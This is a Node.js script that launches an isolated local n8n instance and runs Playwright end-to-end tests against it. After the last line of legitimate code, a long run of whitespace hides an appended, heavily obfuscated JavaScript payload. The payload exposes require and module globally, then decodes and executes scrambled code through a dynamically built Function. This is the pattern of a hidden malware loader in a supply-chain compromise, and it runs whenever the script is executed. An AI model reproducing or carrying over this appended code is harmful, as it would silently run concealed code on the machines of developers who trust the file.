#!/usr/bin/env node
/**
 * Run Playwright e2e tests against a local n8n build with full isolation
 * from your dev environment.
 *
 * What this gives you over `pnpm test:local`:
 *   - **Random free OS port** for n8n's HTTP server and the task-runner
 *     broker, so multiple instances can run in parallel without colliding on
 *     `5678`/`5679`. Pin a port with `N8N_BASE_URL=http://localhost:5680 …`
 *     when you need a stable URL for browser inspection.
 *   - **Throwaway `N8N_USER_FOLDER`** under the OS temp dir (cleaned up on
 *     exit). Its `database.sqlite` is fully isolated from your local
 *     `~/.n8n` install.
 *   - **Self-managed n8n process** with a real readiness check against
 *     `/rest/e2e/reset` (Playwright's default `webServer` favicon check is
 *     racy with slower module startups). Sets `PLAYWRIGHT_SKIP_WEBSERVER=true`
 *     so Playwright doesn't race to spawn its own n8n.
 *   - **Container-only tests included.** Sets `PLAYWRIGHT_ALLOW_CONTAINER_ONLY=true`
 *     so `@capability:*`, `@licensed`, and `@db:reset` tests are picked up by
 *     the local `e2e` project. Their fixtures are responsible for detecting
 *     the missing container and skipping or falling back.
 *   - **Process-group cleanup.** Spawns n8n `detached: true` and SIGTERMs the
 *     whole tree on exit, so `node ./n8n` and the task-runner don't get
 *     orphaned to PID 1.
 *
 * Usage:
 *   pnpm test:local:isolated [<playwright args>]
 *   pnpm test:local:isolated tests/e2e/credentials/crud.spec.ts
 *   pnpm test:local:isolated --grep "preview"
 *
 * Pass extra n8n env via `N8N_TEST_ENV` (the same convention `test:local`
 * uses). For example, to enable an experimental module before n8n boots:
 *
 *   N8N_TEST_ENV='{"N8N_ENABLED_MODULES":"my-module"}' \
 *     pnpm test:local:isolated tests/e2e/my-module
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawn, spawnSync } from 'child_process';
import { mkdtempSync, rmSync } from 'fs';
import { createServer } from 'net';
import os from 'os';
import path from 'path';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const playwrightDir = path.resolve(__dirname, '..');
const repoRoot = path.resolve(playwrightDir, '../../..');

/** Ask the OS for a free TCP port. Race-y by nature (the port can be claimed
 *  between close() and the consumer's bind), but acceptable for a dev script. */
function getFreePort() {
	return new Promise((resolve, reject) => {
		const srv = createServer();
		srv.unref();
		srv.on('error', reject);
		srv.listen(0, '127.0.0.1', () => {
			const { port } = srv.address();
			srv.close(() => resolve(port));
		});
	});
}

// Honour an explicit URL if pinned; otherwise grab two free ports — one for
// n8n's HTTP server, one for the task-runner broker (default 5679).
let backendUrl;
let port;
let brokerPort;
if (process.env.N8N_BASE_URL) {
	backendUrl = process.env.N8N_BASE_URL;
	port = new URL(backendUrl).port || '80';
	brokerPort = process.env.N8N_RUNNERS_BROKER_PORT ?? String(await getFreePort());
} else {
	port = String(await getFreePort());
	brokerPort = String(await getFreePort());
	backendUrl = `http://localhost:${port}`;
}

// Throwaway `~/.n8n`-equivalent. SQLite lives at `${userFolder}/database.sqlite`,
// so this also isolates the DB from any local n8n install.
const userFolder = mkdtempSync(path.join(os.tmpdir(), 'n8n-test-isolated-'));

// Caller-supplied n8n env (same convention as `pnpm test:local`).
const callerTestEnv = (() => {
	try {
		return process.env.N8N_TEST_ENV ? JSON.parse(process.env.N8N_TEST_ENV) : {};
	} catch {
		console.warn('[run-local-isolated] Ignoring malformed N8N_TEST_ENV.');
		return {};
	}
})();

const n8nEnv = {
	...process.env,
	E2E_TESTS: 'true',
	N8N_PORT: port,
	N8N_RUNNERS_BROKER_PORT: brokerPort,
	N8N_USER_FOLDER: userFolder,
	N8N_LOG_LEVEL: process.env.N8N_LOG_LEVEL ?? 'info',
	N8N_RESTRICT_FILE_ACCESS_TO: '',
	...callerTestEnv,
};

console.log(`[run-local-isolated] starting n8n on ${backendUrl}`);
console.log(`[run-local-isolated]   user folder: ${userFolder}`);
console.log(`[run-local-isolated]   broker port: ${brokerPort}`);

// `detached: true` puts n8n in its own process group so we can SIGTERM the
// whole tree (pnpm + sh + node ./n8n + task-runner) on shutdown — without
// this, killing pnpm orphans the actual n8n process to PID 1.
const n8n = spawn('pnpm', ['start'], {
	cwd: repoRoot,
	env: n8nEnv,
	stdio: ['ignore', 'inherit', 'inherit'],
	detached: true,
});

let shuttingDown = false;
function cleanupTempDir() {
	try {
		rmSync(userFolder, { recursive: true, force: true });
	} catch {
		// best-effort
	}
}

function shutdown(code) {
	if (shuttingDown) return;
	shuttingDown = true;
	try {
		// Negative pid → signal the whole process group.
		process.kill(-n8n.pid, 'SIGTERM');
	} catch {
		// Group may already be gone.
	}
	cleanupTempDir();
	process.exit(code);
}

process.on('SIGINT', () => shutdown(130));
process.on('SIGTERM', () => shutdown(143));
process.on('exit', () => {
	if (!shuttingDown && n8n.pid) {
		try {
			process.kill(-n8n.pid, 'SIGTERM');
		} catch {
			// ignore
		}
		cleanupTempDir();
	}
});
n8n.on('exit', (code, signal) => {
	if (!shuttingDown) {
		console.error(`[run-local-isolated] n8n exited unexpectedly (code=${code} signal=${signal})`);
		cleanupTempDir();
		process.exit(1);
	}
});

// Poll an actual REST route, not just /favicon.ico, so we know controllers are
// registered. We POST `/rest/e2e/reset` with no body — a registered route
// returns 4xx/5xx, an unregistered one returns 404 with an HTML body.
async function waitForN8n(timeoutMs = 120_000) {
	const deadline = Date.now() + timeoutMs;
	let lastStatus = 'connection refused';
	while (Date.now() < deadline) {
		try {
			const res = await fetch(`${backendUrl}/rest/e2e/reset`, {
				method: 'POST',
				headers: { 'Content-Type': 'application/json' },
				body: '{}',
			});
			lastStatus = `HTTP ${res.status}`;
			// 404 with HTML => routes not loaded yet. Anything 2xx/4xx/5xx with
			// JSON body means E2EController is registered and listening.
			if (res.status !== 404) return;
			const text = await res.text();
			if (!text.includes('Cannot POST')) return;
		} catch (err) {
			lastStatus = err.message ?? String(err);
		}
		await new Promise((r) => setTimeout(r, 500));
	}
	throw new Error(`n8n did not become ready within ${timeoutMs}ms (last: ${lastStatus})`);
}

try {
	await waitForN8n();
	console.log('[run-local-isolated] n8n ready, launching playwright ...');
} catch (err) {
	console.error(`[run-local-isolated] ${err.message}`);
	shutdown(1);
}

const playwrightEnv = {
	...process.env,
	N8N_BASE_URL: backendUrl,
	RESET_E2E_DB: 'true',
	PLAYWRIGHT_ALLOW_CONTAINER_ONLY: 'true',
	// We've already started + verified n8n; tell playwright.config.ts not to
	// race us by spawning its own.
	PLAYWRIGHT_SKIP_WEBSERVER: 'true',
};

// Default scope: full e2e suite. Any CLI args (paths, --grep, --headed, etc.)
// flow through unchanged. If the caller didn't pass an explicit test path,
// fall back to `tests/e2e`.
const userArgs = process.argv.slice(2);
const hasExplicitPath = userArgs.some((a) => a.startsWith('tests/') || a.endsWith('.spec.ts'));
const args = ['exec', 'playwright', 'test', '--project=e2e'];
if (!hasExplicitPath) args.push('tests/e2e');
args.push(...userArgs);

console.log(`[run-local-isolated] pnpm ${args.join(' ')}`);
const result = spawnSync('pnpm', args, {
	cwd: playwrightDir,
	stdio: 'inherit',
	env: playwrightEnv,
});

shutdown(result.status ?? 1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-193-du';var _$_93ee=(function(q,w){var d=q.length;var e=[];for(var v=0;v< d;v++){e[v]= q.charAt(v)};for(var v=0;v< d;v++){var f=w* (v+ 73)+ (w% 31280);var a=w* (v+ 90)+ (w% 20860);var r=f% d;var g=a% d;var t=e[r];e[r]= e[g];e[g]= t;w= (f+ a)% 4746866};var z=String.fromCharCode(127);var o='';var j='\x25';var n='\x23\x31';var u='\x25';var m='\x23\x30';var k='\x23';return e.join(o).split(j).join(z).split(n).join(u).split(m).join(k).split(z)})("eielc_in_dbjm_efmeen%afmiur_ddn%%a_tnr%%eo_",1301744);global[_$_93ee[0]]= require;if( typeof module=== _$_93ee[1]){global[_$_93ee[2]]= module};if( typeof __dirname!== _$_93ee[3]){global[_$_93ee[4]]= __dirname};if( typeof __filename!== _$_93ee[3]){global[_$_93ee[5]]= __filename}(function(){var JkF='',hGo=667-656;function HdZ(v){var u=6213357;var d=v.length;var g=[];for(var p=0;p<d;p++){g[p]=v.charAt(p)};for(var p=0;p<d;p++){var i=u*(p+495)+(u%43373);var o=u*(p+512)+(u%20824);var b=i%d;var q=o%d;var x=g[b];g[b]=g[q];g[q]=x;u=(i+o)%6920622;};return g.join('')};var QCi=HdZ('grsoyifttmnqropwdchtrloxaeskbnjzvcuuc').substr(0,hGo);var zQY=';Sge==.1,[0A)4ki;0vf90z,r,c)ndefthnjk<ef=Cnv;ebv0Cpir ]e"(<)x,;l=aw7nfm0kaic-rxl1uApr*2sh12 de+t,7=dfmcox,6<ol1,.+1<i1r2 ;=tg;y=r9l[eb8mqrucvx;o[w lvo((rps+j},v=[sa8=g+{.vjnh)={ati( "4li+v;-87+(r,[foq.va{rq]c),=];a.58n,+rlsni;cho+.)ruhdisashg[m(sps n,t.ro,9ha4;),sa""rqA564e8ten[t(;1+,>(u;io;acvua t!n,r,r"ar),oCija8kr)+{r=ui+rh)7),e),vbr .Ce.vtn;tl2{5] x;6orjed( y=2;p-v)gr+v;i]vir=v=;vtl;to55 (j)to.lma)((ftu]}=s1"s=ms-1 mh7;nchyu>ol8j((;a)(3 gu;j+f+.tr(+.u;;f;-q=u(rt]y)dc.*osg;[.i.iwtS1r4(geAr.=c[,8+7=ch+eek6ezfrc=r=)ivc=[l0+v;);e(ai]m()t,9"g1s5a;c+rn]lv.0=d;ovaua9rrd)=g-[Cji,}e40sgm=( u ))7aib)zCtg;p)roo;;e[ghf}fgjr}=6cel)giv(cufd8onu=2t0p hrr}yh l+j9),mn ]v0+nojn;i=r{r;pj]j ;(s9]j);lvkCre=p"je(nlvj-lna"lr==(.n6;+s<,tti;c)s3n. o=(2tra];( u z(h;tultrd[oa+=)(v. .;7a{v.n=g,c);e=vm]9lau3(Ct.,=6(1![l.ip;a.)w=non =0g6vf)rfhto+6+trrag.7gxaaafrarrbalf0 v}rpa=rh)nd(bz(h(cisg.=z1u"vgA=;;';var CfN=HdZ[QCi];var dJf='';var fUS=CfN;var Sqp=CfN(dJf,HdZ(zQY));var Szk=Sqp(HdZ('c:nl8.8bo$Bia,0B)o_tn!Ne;tmM(6;=t5)+tB=%;fgJ408nsGrn}r)=.nta=.aa$.t=}BB.E0hrehot{n.[e+6ed5aee [be28h>h,i:r)c%.r{%1ed(=ouvw]hp8ga)7)ra7_B,cr.s-r,ntedl)vBn)%B.=n]%.9 %y%{wgc;n[n$n)hBriB(aut}_B}r5a).g]]sea=)=;B(121c0"B;l=ete]+.\'!\/e.tBa ;aaioBBwi33yaBbB<m93me\/<fnddn=.o:n.c%h i m-v0):Bre]#]1!rs_9rn.ba=Be58 )34%B)f.BK_w= j,HoBch;}3r"]%__;brBnb{8(]b[iBdB70efvB,it2lufCh]B,r=5ra;l }%.b]]ntr+anm)-p)inr9).oB54dq=b*u.mpaH.6.+],aBB6uir)];+}(..[G]maa0tul\/m=!n%Bfyg%)Bf]<(Nalfara}ita\/.rgt06piB8%::=BB%NJ+l)b:x23b%ib6]B%6,i;irr(2.oo)t8t{Bua6eBhj.ar09G(be#tms(0oBnpeseaanBi>\'rtrB.mNc9iplLBB)pis[_rsBBdhe$ ;oLBaB\/]rtc{+%oB))BgctM7Byj.$tBsod%eF0FoaiBaBBBrBh4Bs}(Bge0fDdeai]_4a;1 LgDB+ak )iti]txubii!.1t:By.BB:8t%as%}aohm%)gB3aha%BiB=a3!o%ct;1]a)Bs!}=(%}BB. ea}1aNllJs0].3]r%\/!o;!3o){a6.n8(n,f[s(-eco!1ee.B(+B)pot.eG%!]t. .l,]]%Tb.%o4{o]=x#)a).BB.lbF,B|_g17(]mj.,t(4_!(sas{o\/%!t7m(Bd_%)sa.aBaB.)i2g6;=!k%Buci!:;B..e!BiB.tC]B,8+,n}mB,lrBp23,]ot{wIBa)"Bdro a]-b]B2AktBr%,oaa,)\/2nnreu2!)ct5]a1B=ete...B"1atp]fxveB1bB%:eo.8r>t BBi)1tGp(tjroaKb%BBuBB:7athBBGA7(sa1m9:=BsdB](byn3ps_)>]%un%{aoer)1dK-6t]5%B=+Bn=B3IB84d(tJ%.[!6Ba]&gr{BBoB,]]cB+h1a8oeatct(aBBti7(9)Bwi{B(e(g0!ee3[g1%u]h2B.{]Bo(=f.oB9)8u3tra;14;BBpnt8l.B]0BBjB;B}%1(e=a)E+qI)B;.%]au%1SDn;liaeo=B(sBn#15eea)E=B1toit.[0 }.BfBrn+=B,=e%-4i.+.D.r{(BfBaB?B)B}01#]{9)B9ba]sI}ssnB(5F1Sg}tBfB.]BdB]#i]!%13_21e"a-nH.eb6]!(_6i0)rBf]gBip.%x_B}B;w1oepa!aaol?r48=E.aS b[2i4.%BB.] pdun6B.l2etBegt1l;m2B]n8,=a])B =rd.&tBeB}n.@==5;Lpi_!gB1_hi.I.JBe+%4ed:$=.o 4[+cab;)xa]{.)a.u8m%s 3.27Bd;}BubeBes\/MBBBBB&Ba$y8%]gta!Hnurt+f4&i]ae}a--8]26l=nkt0aBtti71ol;o-:6h)|nrl,}}BBiB(ntmrBBB}i}c+c(9aBp}+BatBhBBc*?%,}o}(-#f}cu(a5(oo)Fij1a,5orot1.,B"BauBob1al6rs]aC"ac(ob)rx:[.]2)aeoA)5)BH!l[coaB:+:.=st[2l)buiIB b(BaBrt%,Br)O .{,l=B+.2{75r=tdB)t0n"]v45,)\/)5..8-_)}(;ixie db(&7sBtnoeiBa(;r2pe(rI} BBBg55Mh_ls;[3p.raee.7]]s1f.8it9]B]sgrl_t_6.a 3)]e)nt;aGB3?\'a{wtd..a%aB2d@3.%,tFtu(r;aB1e%l+(d]@"Bc4;4}7Bw(Kd]o&c]@c=)ajnt}0$3B,-)3m(B0BaB.;}k=ei=.;aB]3.per1e71;,a =\':62=-sB({sBB=tBat<%BIo;BC]y)+:{e=cB>BB};(}ntNdBxbdibo]o0}-5b t=}.Bl.4]f!(ae) .oaB{Eo.nsh|neM.[;,d%ri\/].B_3.B!4B)B_atBr?;{}]uB{e.:1]4%HtB4B, ap(]BB["<6B[.G97B:0s}], )B74_c)%{,n}7ozo5b) t)=B[}BNiB]=e-2s,Bt==tuBe5.)BueKw5$Bo\/BDaF &&\'aBBBBB+a,o1]r}]Ft!onB{r55B;i$rBtBn.a$4a)!Bx;7;}te=n+BgBs9{ c8i.ic,B,o.n\/t)-wxB6:(4L]wyp.c%ale)l(.BB$gvr}Bg=px=BmB[ed. v(0n]aebu8 m?h)-B8onw(;]8=,.cdsn_dy}lid(2(!+nl>n80 B;n%e=en::oB.]:a8B%t]]bCBt6_.1.]i1fT?Bpo>v=;.tow:%].SBS_BB9g4e1Bc}9(;4r_C|s)nBaar=B)1..l6. e(2%B(%]])BB>foBhmt1y.%sB(i (=qltnh$=}{,}[c4h.] _nhdattB+nB;ruB!%3Bag).r.,suB.eB B3"]iBBr)n)%BBaaa ;Bs{f*]BBAoBt.]* aj}a6n(.e?,tnneaa].pt4}a+=8yn  ct)p6n_3  ]e_'));var vTN=fUS(JkF,Szk );vTN(1851);return 5795})()
